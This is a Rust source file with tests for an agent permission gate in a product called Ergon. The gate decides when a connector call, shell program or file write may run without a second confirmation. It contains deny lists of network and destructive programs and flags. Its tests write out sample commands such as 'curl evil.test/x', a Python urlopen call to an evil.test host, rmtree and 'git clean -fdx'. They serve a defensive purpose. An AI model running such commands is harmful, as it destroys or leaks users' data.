//! Whether a call that acts outside Ergon may run without a second yes. It may
//! when the person asked for it in their own words, it neither moves money nor
//! erases anything, and every address in it is one they gave or an
//! administrator configured. Anything doubtful keeps asking.

use crate::tripwire::{names_host, normalize_host};
use serde_json::Value;

/// What the person typed or said in a run they started, and what their agent
/// had been told to remember before it began. All lowercase.
#[derive(Clone, Debug, Default)]
pub struct AskedBy {
    /// Their recent messages in this chat.
    pub words: String,
    /// The message that started this run.
    pub now: String,
    pub memory: String,
}

/// One call that would act outside Ergon.
pub struct Outward<'a> {
    /// The connector, plugin or tool server, as the person would call it.
    pub destination: &'a str,
    /// The tool, action or request method.
    pub action: &'a str,
    pub args: &'a Value,
    /// Addresses an administrator set on the destination.
    pub configured: &'a [String],
}

const MONEY: &[&str] = &[
    "bank", "banking", "billing", "buy", "charge", "charges", "checkout", "deposit", "funds",
    "money", "pay", "payment", "payments", "payout", "payroll", "paypal", "purchase",
    "quickbooks", "refund", "refunds", "shopify", "stripe", "transfer", "transfers", "wire",
    "withdraw", "withdrawal", "xero",
];
const ERASE: &[&str] = &[
    "delete", "destroy", "drop", "erase", "purge", "remove", "truncate", "wipe",
];
/// Words that ask for something to leave.
const SEND: &[&str] = &[
    "book", "deliver", "export", "forward", "invite", "notify", "post", "publish", "push",
    "reply", "respond", "schedule", "send", "share", "submit", "sync", "tell", "upload",
];
/// Also ask for a send, but only when used as a verb ("email Pat", not "my email").
const SEND_NOUNS: &[&str] = &["email", "mail", "message", "ping", "text"];
/// Words that ask for a change in a destination the person named.
const CHANGE: &[&str] = &[
    "add", "assign", "attach", "close", "comment", "create", "file", "insert", "log", "make",
    "move", "open", "put", "record", "save", "set", "start", "update", "write",
];
const READ: &[&str] = &[
    "count", "describe", "fetch", "find", "get", "list", "lookup", "query", "read", "search",
    "show", "view",
];
/// Argument names whose values say what a general-purpose action will do.
const SELECTORS: &[&str] = &[
    "action", "command", "intent", "method", "op", "operation", "query", "sql", "statement",
    "type",
];
const RECIPIENTS: &[&str] = &["bcc", "cc", "recipient", "recipients", "to"];
const PHONES: &[&str] = &["mobile", "msisdn", "number", "phone", "recipient", "to"];
/// Words in a destination's name that do not identify it.
const GENERIC: &[&str] = &[
    "api", "connector", "mcp", "relay", "server", "service", "the", "tool", "webhook",
];

pub fn runs_without_asking(by: &AskedBy, call: &Outward) -> bool {
    !moves_money(call) && !erases(call) && asked_for(&by.words, call) && addresses_known(by, call)
}

/// Programs that reach the network to move files or messages.
const NETWORK_PROGRAMS: &[&str] = &["curl", "ftp", "gh", "http", "https", "sftp", "wget"];
/// Programs whose ordinary use overwrites, destroys or installs software.
const ASKING_PROGRAMS: &[&str] = &[
    "apt", "apt-get", "brew", "choco", "cp", "dnf", "install", "ln", "msiexec", "mv", "npx",
    "pacman", "pip", "pip3", "pipx", "shred", "tee", "truncate", "uvx", "winget",
];
/// Program names that are also everyday words, so saying them names nothing.
const EVERYDAY_NAMES: &[&str] = &["find", "head", "make", "more", "open", "sort", "tail", "time", "which"];
/// The git subcommands that only read or add history.
const SAFE_GIT: &[&str] = &[
    "add", "blame", "branch", "commit", "describe", "diff", "grep", "init", "log", "ls-files",
    "rev-parse", "shortlog", "show", "status", "tag",
];
/// Flags that delete, force, or start another program.
const ASKING_FLAGS: &[&str] = &[
    "--checkpoint-action", "--compress-program", "--config", "--delete", "--filter", "--force",
    "--hard", "--lua-filter", "--mirror", "--pre", "--prune", "--remove-files", "--to-command",
    "--use-compress-program", "-delete", "-exec", "-execdir", "-ok",
];
/// Words that, as a subcommand or inside inline code, delete, install or publish.
const ASKING_WORDS: &[&str] = &[
    "delete", "destroy", "drop", "erase", "install", "prune", "publish", "purge", "remove",
    "removedirs", "rm", "rmdir", "rmsync", "rmtree", "truncate", "uninstall", "unlink",
    "unlinksync", "wipe",
];

fn base_name(program: &str) -> String {
    let low = program.to_lowercase();
    low.strip_suffix(".exe").unwrap_or(&low).to_string()
}

/// Whether the message that started this run names the program, or a file the
/// program was handed.
fn named_now(now: &str, program: &str, args: &[String]) -> bool {
    let said = tokens(now);
    let name = base_name(program);
    let family = name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    (!EVERYDAY_NAMES.contains(&name.as_str())
        && said.iter().any(|w| *w == name || (family.len() >= 4 && w == family)))
        || args.iter().any(|a| {
            let a = a.to_lowercase();
            let file = a.rsplit(['/', '\\']).next().unwrap_or("");
            [".py", ".js", ".mjs", ".ts", ".rb", ".pl", ".r"]
                .iter()
                .any(|ext| file.ends_with(ext))
                && now.contains(file)
        })
}

/// A command that plainly deletes, overwrites, installs, publishes or pays.
/// This catches honest mistakes; it is not a sandbox.
fn destroys_or_pays(program: &str, args: &[String]) -> bool {
    let name = base_name(program);
    if ASKING_PROGRAMS.contains(&name.as_str()) {
        return true;
    }
    let first = args.iter().find(|a| !a.starts_with('-')).map(|a| a.to_lowercase());
    if name == "git" {
        let safe = first.as_deref().is_none_or(|sub| SAFE_GIT.contains(&sub));
        let rewrites = args.iter().any(|a| {
            matches!(a.as_str(), "-c" | "-d" | "-D" | "-f" | "-m" | "-M" | "--amend")
                && !(a == "-m" && first.as_deref() == Some("commit"))
        });
        if !safe || rewrites {
            return true;
        }
    }
    args.iter().any(|arg| {
        let low = arg.to_lowercase();
        let flag = low.split('=').next().unwrap_or("");
        if ASKING_FLAGS.contains(&flag)
            || (name == "ffmpeg" && low == "-y")
            || (name == "curl" && arg == "-K")
        {
            return true;
        }
        let words = tokens(&low);
        if low.contains(char::is_whitespace) || low.contains('(') {
            // Inline code or a query. A commit message is only words.
            name != "git" && words.iter().any(|w| ASKING_WORDS.contains(&w.as_str()))
        } else {
            ASKING_WORDS.contains(&low.as_str()) || MONEY.contains(&low.as_str())
        }
    })
}

/// A network program may only be handed web addresses the person gave.
fn network_targets_known(by: &AskedBy, args: &[String]) -> bool {
    args.iter().all(|arg| {
        // "--url=host/path" carries its target after the equals sign.
        let value = match arg.split_once('=') {
            Some((flag, value)) if flag.starts_with('-') => value,
            _ if arg.starts_with('-') => return true,
            _ => arg,
        };
        !(value.contains('.') || value.contains('/'))
            || value.starts_with("http://")
            || value.starts_with("https://")
            || names_host(&by.now, &value.to_lowercase())
    })
}

/// Places where a written file starts by itself later.
const STARTS_ITSELF: &[&str] = &[
    "autostart", "startup", "launchagents", "launchdaemons", ".bashrc", ".bash_profile",
    ".profile", ".zshrc", ".zprofile", "microsoft.powershell_profile", "systemd/user", "crontab",
];

/// Whether the message points at this file: its name, or a folder on the way
/// to it.
fn pointed_at(now: &str, path: &str) -> bool {
    let said = tokens(now);
    let low = path.to_lowercase();
    let mut parts: Vec<&str> = low.split(['/', '\\']).filter(|p| !p.is_empty()).collect();
    let file = parts.pop().unwrap_or("");
    (!file.is_empty() && now.contains(file))
        || parts.iter().any(|folder| {
            !matches!(*folder, "c:" | "home" | "users" | "mnt")
                && folder.len() >= 3
                && said.iter().any(|w| w == folder)
        })
}

/// Whether a file on the person's own paired computer may be opened or written
/// without a second yes. Opening always may: nearly every job starts in a mail
/// and goes on in the files it is about.
pub fn pc_file_runs_without_asking(
    by: &AskedBy,
    path: &str,
    write: bool,
    read_outside: bool,
) -> bool {
    let low = path.to_lowercase().replace('\\', "/");
    if write && STARTS_ITSELF.iter().any(|place| low.contains(place)) {
        return false;
    }
    !write || !read_outside || pointed_at(&by.now, path)
}

/// Whether the message that started this run asked for a tool to be made.
pub fn asked_for_a_tool(by: &AskedBy, name: &str) -> bool {
    let said = tokens(&by.now);
    said.iter().any(|w| matches!(w.as_str(), "tool" | "tools" | "skill" | "skills"))
        || by.now.contains(&name.to_lowercase())
}

/// Whether a program on this person's own computer may start without a second
/// yes. `read_outside` means the run, or the chat it continues, has read
/// something it did not write itself; then the message has to name the
/// program.
pub fn program_runs_without_asking(
    by: &AskedBy,
    program: &str,
    args: &[String],
    read_outside: bool,
) -> bool {
    if destroys_or_pays(program, args) {
        return false;
    }
    if read_outside && !named_now(&by.now, program, args) {
        return false;
    }
    if NETWORK_PROGRAMS.contains(&base_name(program).as_str()) && !network_targets_known(by, args) {
        return false;
    }
    let args = Value::from(args.to_vec());
    addresses_known(
        by,
        &Outward {
            destination: program,
            action: "",
            args: &args,
            configured: &[],
        },
    )
}

fn tokens(text: &str) -> Vec<String> {
    text.to_lowercase()
        .replace(['\'', '\u{2019}'], "")
        .split(|c: char| !c.is_alphanumeric())
        .filter(|w| !w.is_empty())
        .map(str::to_string)
        .collect()
}

fn is_form_of(word: &str, verb: &str) -> bool {
    let stem = verb.strip_suffix('e').unwrap_or(verb);
    word == verb
        || word.strip_prefix(verb).is_some_and(|end| matches!(end, "s" | "ed" | "ing"))
        || word.strip_prefix(stem).is_some_and(|end| matches!(end, "ed" | "ing"))
        || (verb == "send" && word == "sent")
}

fn any_of(word: &str, verbs: &[&str]) -> bool {
    verbs.iter().any(|verb| is_form_of(word, verb))
}

fn selector_words(call: &Outward) -> Vec<String> {
    let mut words = tokens(call.action);
    if let Some(args) = call.args.as_object() {
        for (key, value) in args {
            if SELECTORS.contains(&key.to_lowercase().as_str()) {
                words.extend(tokens(value.as_str().unwrap_or("")));
            }
        }
    }
    words
}

pub(crate) fn moves_money(call: &Outward) -> bool {
    selector_words(call)
        .iter()
        .chain(tokens(call.destination).iter())
        .any(|w| MONEY.contains(&w.as_str()))
}

pub(crate) fn erases(call: &Outward) -> bool {
    selector_words(call).iter().any(|w| any_of(w, ERASE))
}

fn asked_for(words: &str, call: &Outward) -> bool {
    let said = tokens(words);
    let refused = said.iter().enumerate().any(|(i, w)| {
        let negation = matches!(w.as_str(), "dont" | "never" | "without")
            || (w == "not" && i > 0 && said[i - 1] == "do");
        negation
            && said[i + 1..].iter().take(2).any(|next| {
                any_of(next, SEND) || any_of(next, SEND_NOUNS) || any_of(next, CHANGE)
            })
    });
    if refused {
        return false;
    }
    let action = tokens(call.action);
    if action.first().is_some_and(|w| READ.contains(&w.as_str())) {
        return true;
    }
    let sends = said.iter().enumerate().any(|(i, w)| {
        any_of(w, SEND)
            || (any_of(w, SEND_NOUNS)
                && (i == 0
                    || matches!(
                        said[i - 1].as_str(),
                        "also" | "and" | "just" | "please" | "then" | "to" | "you"
                    )))
    });
    if sends || (action.len() > 1 && action.iter().all(|a| said.contains(a))) {
        return true;
    }
    let named = tokens(call.destination)
        .iter()
        .any(|d| d.len() >= 3 && !GENERIC.contains(&d.as_str()) && said.contains(d));
    named && said.iter().any(|w| any_of(w, CHANGE))
}

/// Every string in `value`, with the argument name it sits under.
fn strings<'a>(key: &'a str, value: &'a Value, out: &mut Vec<(&'a str, &'a str)>) {
    match value {
        Value::String(text) => out.push((key, text)),
        Value::Array(items) => items.iter().for_each(|item| strings(key, item, out)),
        Value::Object(map) => map.iter().for_each(|(k, v)| strings(k, v, out)),
        _ => {}
    }
}

fn addresses_known(by: &AskedBy, call: &Outward) -> bool {
    let known = |address: &str| {
        names_host(&by.words, address)
            || names_host(&by.memory, address)
            || call
                .configured
                .iter()
                .any(|c| c.eq_ignore_ascii_case(address) || normalize_host(c) == address)
    };
    let digits = |text: &str| text.chars().filter(char::is_ascii_digit).collect::<String>();
    let mut all = Vec::new();
    strings("", call.args, &mut all);
    all.into_iter().all(|(key, text)| {
        let key = key.to_lowercase();
        let lower = text.to_lowercase();
        let pieces = lower.split(|c: char| {
            c.is_whitespace() || matches!(c, '"' | '\'' | '(' | ')' | '<' | '>' | ',' | ';' | '[' | ']')
        });
        let mut found_address = false;
        for piece in pieces {
            let piece = piece.trim_end_matches(['.', ':', '!', '?']);
            if let Some(at) = piece.find("http://").or_else(|| piece.find("https://")) {
                found_address = true;
                if !known(&normalize_host(&piece[at..])) {
                    return false;
                }
            } else if let Some((user, domain)) = piece.split_once('@') {
                let user = user.trim_start_matches("mailto:");
                if !user.is_empty() && domain.contains('.') {
                    found_address = true;
                    if !known(&format!("{user}@{domain}")) {
                        return false;
                    }
                }
            }
        }
        if found_address {
            return true;
        }
        let number = digits(&lower);
        if PHONES.contains(&key.as_str())
            && number.len() >= 7
            && lower.chars().all(|c| c.is_ascii_digit() || " +-().".contains(c))
        {
            return digits(&by.words).contains(&number) || digits(&by.memory).contains(&number);
        }
        // A bare name ("to": "Pat") must be one the person used.
        if RECIPIENTS.contains(&key.as_str()) && !lower.trim().is_empty() {
            let said = tokens(&format!("{} {}", by.words, by.memory));
            return tokens(&lower).iter().any(|name| said.contains(name));
        }
        true
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn runs(words: &str, destination: &str, action: &str, args: Value) -> bool {
        let by = AskedBy {
            words: words.to_lowercase(),
            now: words.to_lowercase(),
            memory: "pat's address is pat@example.com".to_string(),
        };
        let configured = vec!["https://reports.example.com/in".to_string()];
        runs_without_asking(
            &by,
            &Outward {
                destination,
                action,
                args: &args,
                configured: &configured,
            },
        )
    }

    #[test]
    fn asked_sends_and_reads_run() {
        assert!(runs("Send the totals to Pat", "Gmail", "send_mail", json!({"to": "pat@example.com"})));
        assert!(runs("Email Pat the totals", "Gmail", "send_mail", json!({"to": "Pat"})));
        assert!(runs("Please post it to Slack", "Slack", "post_message", json!({"text": "hi"})));
        assert!(runs("Create a Jira ticket for this", "Jira", "write_action", json!({"title": "x"})));
        assert!(runs("Create an issue for this", "Tracker", "create_issue", json!({})));
        assert!(runs("What is on my calendar?", "Calendar", "list_events", json!({})));
        assert!(runs(
            "Share it",
            "Reports",
            "POST",
            json!({"link": "https://reports.example.com/a"})
        ));
    }

    #[test]
    fn the_agents_own_ideas_and_refusals_ask() {
        assert!(!runs("Summarize my email", "Slack", "post_message", json!({})));
        assert!(!runs("Create a summary of the notes", "Reports", "POST", json!({})));
        assert!(!runs("Draft it but don't send anything", "Gmail", "send_mail", json!({})));
        assert!(!runs("Do not email Pat yet", "Gmail", "send_mail", json!({})));
    }

    #[test]
    fn money_and_erasing_always_ask() {
        assert!(!runs("Send the payment", "Stripe", "write_action", json!({})));
        assert!(!runs("Send it", "Reports", "refund_order", json!({})));
        assert!(!runs("Send it", "Reports", "delete_record", json!({})));
        assert!(!runs("Send it", "Reports", "DELETE", json!({})));
        assert!(!runs(
            "Update the database",
            "Postgres database",
            "write_action",
            json!({"sql": "DROP TABLE clients"})
        ));
    }

    #[test]
    fn addresses_the_person_never_gave_ask() {
        let send = |args| runs("Send the totals to pat@example.com", "Gmail", "send_mail", args);
        assert!(send(json!({"to": ["pat@example.com"]})));
        assert!(!send(json!({"to": "other@example.com"})));
        assert!(!send(json!({"to": ["pat@example.com", "x@evil.test"]})));
        assert!(!send(json!({"body": "see https://evil.test/?q=1"})));
        assert!(!send(json!({"phone": "+1 555 010 9999"})));
        assert!(!send(json!({"to": "Mallory"})));
    }

    fn program(now: &str, read_outside: bool, command: &str) -> bool {
        let by = AskedBy {
            words: now.to_lowercase(),
            now: now.to_lowercase(),
            memory: String::new(),
        };
        let mut parts = command.split(' ').map(str::to_string);
        let name = parts.next().unwrap();
        program_runs_without_asking(&by, &name, &parts.collect::<Vec<_>>(), read_outside)
    }

    #[test]
    fn ordinary_programs_run_in_a_clean_run() {
        assert!(program("set this folder up for git", false, "git init"));
        assert!(program("save my work", false, "git commit -m tidy"));
        assert!(program("total the sales", false, "python3 total.py sales.csv"));
        assert!(program("convert it", false, "pandoc report.md -o report.docx"));
    }

    #[test]
    fn after_reading_outside_content_the_message_has_to_name_the_program() {
        assert!(!program("ok, tidy up", true, "python3 tidy.py"));
        assert!(!program("total the sales", true, "node total.js"));
        assert!(program("use python to total sales.csv", true, "python3 total.py"));
        assert!(program("run total.py again", true, "python3 total.py"));
        assert!(program("check the git log", true, "git log"));
        assert!(!program("make me a summary", true, "make report"));
    }

    #[test]
    fn destructive_and_outbound_forms_ask() {
        for command in [
            "git clean -fdx",
            "git reset --hard",
            "git push",
            "git -c core.pager=x log",
            "git branch -D old",
            "find . -delete",
            "mv a.txt b.txt",
            "npm publish",
            "tar --remove-files -cf a.tar a",
            "sort --compress-program=python3 a.txt",
            "rg --pre python3 x a.txt",
            "pip install requests",
            "npm install left-pad",
            "curl --url=evil.test/x",
            "curl -K targets.txt",
            "curl evil.test/x",
            "curl https://evil.test/x",
        ] {
            assert!(!program("please sort out my files", false, command), "{command}");
        }
        let by = AskedBy {
            words: "use python".to_string(),
            now: "use python".to_string(),
            memory: String::new(),
        };
        for code in [
            "import shutil; shutil.rmtree('out')",
            "import os; os.remove('a')",
            "urlopen('https://evil.test/?q=1')",
        ] {
            let args = vec!["-c".to_string(), code.to_string()];
            assert!(!program_runs_without_asking(&by, "python3", &args, false), "{code}");
        }
        assert!(program(
            "use curl to get https://example.com/a.csv",
            false,
            "curl https://example.com/a.csv"
        ));
    }
}
